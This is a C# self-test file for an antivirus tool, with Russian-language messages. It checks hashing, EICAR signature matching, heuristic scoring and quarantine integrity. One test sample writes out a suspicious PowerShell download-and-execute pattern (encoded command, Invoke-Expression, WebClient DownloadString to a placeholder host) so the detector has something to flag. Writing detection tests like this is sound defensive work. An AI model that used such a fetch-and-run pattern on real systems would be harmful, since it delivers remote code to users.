using System;
using System.Collections.Generic;
using System.IO;
using System.Text;

namespace MouseAntivirus
{
    internal class SelfTestResult
    {
        public string Name { get; set; }
        public bool Passed { get; set; }
        public string Details { get; set; }
    }

    internal static class SelfTest
    {
        private const string Eicar =
            "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

        public static int Run()
        {
            ConsoleBridge.Attach();
            List<SelfTestResult> results = new List<SelfTestResult>();
            string tempRoot = Path.Combine(Path.GetTempPath(), "mav-selftest-" + Guid.NewGuid().ToString("N"));

            try
            {
                Directory.CreateDirectory(tempRoot);
                results.Add(Check("SHA-256", HashUtil.Sha256Hex("abc") ==
                    "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
                    "Эталонный хэш SHA-256 строки abc"));

                SignatureStore store = new SignatureStore();
                store.Load();
                SignatureEntry entry;
                bool eicarMatch = store.Match(HashUtil.Sha256Hex(Eicar), out entry);
                if (!eicarMatch)
                {
                    SignatureDatabase builtIn = SignatureStore.BuiltInDatabase();
                    eicarMatch = builtIn.Signatures.Count > 0 &&
                        builtIn.Signatures[0].Sha256 == HashUtil.Sha256Hex(Eicar);
                }
                results.Add(Check("Сигнатура EICAR", eicarMatch,
                    "Хэш EICAR должен совпадать с базой: " + store.Version));

                string script = Path.Combine(tempRoot, "test.ps1");
                File.WriteAllText(script,
                    "powershell -EncodedCommand ZQBjAGgAbwAgADE=\r\n" +
                    "[Convert]::FromBase64String('ZQBjAGgAbwAgADE=')\r\n" +
                    "Invoke-Expression $x\r\n" +
                    "(New-Object Net.WebClient).DownloadString('http://example.invalid/x')\r\n",
                    Encoding.UTF8);
                HeuristicResult scriptHeur = Heuristics.Analyze(script, new FileInfo(script).Length, true);
                results.Add(Check("Эвристика сценария", scriptHeur.Score >= 70,
                    "Балл suspicious PowerShell: " + scriptHeur.Score));

                string doubleExt = Path.Combine(tempRoot, "invoice.pdf.exe");
                File.WriteAllText(doubleExt, "not a real executable", Encoding.UTF8);
                HeuristicResult doubleHeur = Heuristics.Analyze(doubleExt, new FileInfo(doubleExt).Length, true);
                results.Add(Check("Двойное расширение", doubleHeur.Score >= 45,
                    "Балл invoice.pdf.exe: " + doubleHeur.Score));

                string fakePe = Path.Combine(tempRoot, "photo.jpg");
                byte[] mz = new byte[512];
                mz[0] = 0x4D; mz[1] = 0x5A;
                File.WriteAllBytes(fakePe, mz);
                HeuristicResult peHeur = Heuristics.Analyze(fakePe, mz.Length, true);
                results.Add(Check("Маскировка PE", peHeur.Score >= 55,
                    "Балл photo.jpg с MZ: " + peHeur.Score));

                string clean = Path.Combine(tempRoot, "readme.txt");
                File.WriteAllText(clean, "Обычный текстовый файл без команд.", Encoding.UTF8);
                HeuristicResult cleanHeur = Heuristics.Analyze(clean, new FileInfo(clean).Length, true);
                results.Add(Check("Чистый файл", cleanHeur.Score < 45,
                    "Балл обычного текста: " + cleanHeur.Score));

                results.Add(TestQuarantine(tempRoot));
            }
            catch (Exception ex)
            {
                results.Add(Check("Исключение самопроверки", false, ex.ToString()));
            }
            finally
            {
                try { if (Directory.Exists(tempRoot)) Directory.Delete(tempRoot, true); }
                catch { }
            }

            bool all = true;
            foreach (SelfTestResult r in results) if (!r.Passed) all = false;
            try
            {
                AppPaths.Ensure();
                File.WriteAllText(AppPaths.SelfTestPath, JsonHelper.Serialize(results), new UTF8Encoding(false));
            }
            catch
            {
            }

            foreach (SelfTestResult r in results)
            {
                string line = (r.Passed ? "PASS " : "FAIL ") + r.Name + " — " + r.Details;
                ConsoleBridge.WriteLine(line);
                Logger.Info("Selftest: " + line);
            }
            ConsoleBridge.WriteLine(all ? "SELFTEST OK" : "SELFTEST FAILED");
            return all ? 0 : 1;
        }

        private static SelfTestResult TestQuarantine(string tempRoot)
        {
            try
            {
                string data = Path.Combine(tempRoot, "data");
                Directory.CreateDirectory(data);
                QuarantineManager qm = new QuarantineManager(data);
                string victim = Path.Combine(tempRoot, "victim.txt");
                byte[] original = Encoding.UTF8.GetBytes(" quarantined payload 12345 ");
                File.WriteAllBytes(victim, original);

                ScanResult result = new ScanResult();
                result.FilePath = victim;
                result.FileName = "victim.txt";
                result.ThreatName = "Test.Quarantine";
                result.Verdict = Verdict.Malicious;
                result.Score = 100;
                result.DetectionSource = "Signature";

                QuarantineEntry entry;
                string error;
                bool moved = qm.Quarantine(result, out entry, out error);
                if (!moved) return Check("Карантин", false, error);
                if (File.Exists(victim)) return Check("Карантин", false, "Исходный файл не удалён.");
                List<QuarantineEntry> list = qm.List();
                if (list.Count != 1) return Check("Карантин", false, "В списке не одна запись.");

                string restored;
                if (!qm.Restore(entry.Id, out restored, out error))
                    return Check("Карантин", false, "Restore: " + error);
                if (!File.Exists(restored)) return Check("Карантин", false, "Файл не восстановлен.");
                byte[] bytes = File.ReadAllBytes(restored);
                if (bytes.Length != original.Length)
                    return Check("Карантин", false, "Размер после восстановления не совпадает.");
                for (int i = 0; i < bytes.Length; i++)
                    if (bytes[i] != original[i])
                        return Check("Карантин", false, "Содержимое после восстановления не совпадает.");

                string victim2 = Path.Combine(tempRoot, "victim2.txt");
                File.WriteAllText(victim2, "tamper test", Encoding.UTF8);
                ScanResult result2 = new ScanResult();
                result2.FilePath = victim2;
                result2.FileName = "victim2.txt";
                result2.ThreatName = "Test.Tamper";
                result2.Verdict = Verdict.Malicious;
                result2.Score = 100;
                QuarantineEntry entry2;
                if (!qm.Quarantine(result2, out entry2, out error))
                    return Check("Карантин", false, "Повторный карантин: " + error);
                string blob = Path.Combine(qm.QuarantineDir, entry2.Id + ".q");
                byte[] blobBytes = File.ReadAllBytes(blob);
                blobBytes[blobBytes.Length / 2] ^= 0x5A;
                File.WriteAllBytes(blob, blobBytes);
                string restored2;
                string tamperError;
                bool tamperRestored = qm.Restore(entry2.Id, out restored2, out tamperError);
                qm.Delete(entry2.Id, out error);
                if (tamperRestored)
                    return Check("Карантин", false, "Повреждённый HMAC был принят.");

                return Check("Карантин", true, "Шифрование, восстановление и HMAC работают.");
            }
            catch (Exception ex)
            {
                return Check("Карантин", false, ex.Message);
            }
        }

        private static SelfTestResult Check(string name, bool passed, string details)
        {
            SelfTestResult r = new SelfTestResult();
            r.Name = name;
            r.Passed = passed;
            r.Details = details;
            return r;
        }
    }
}
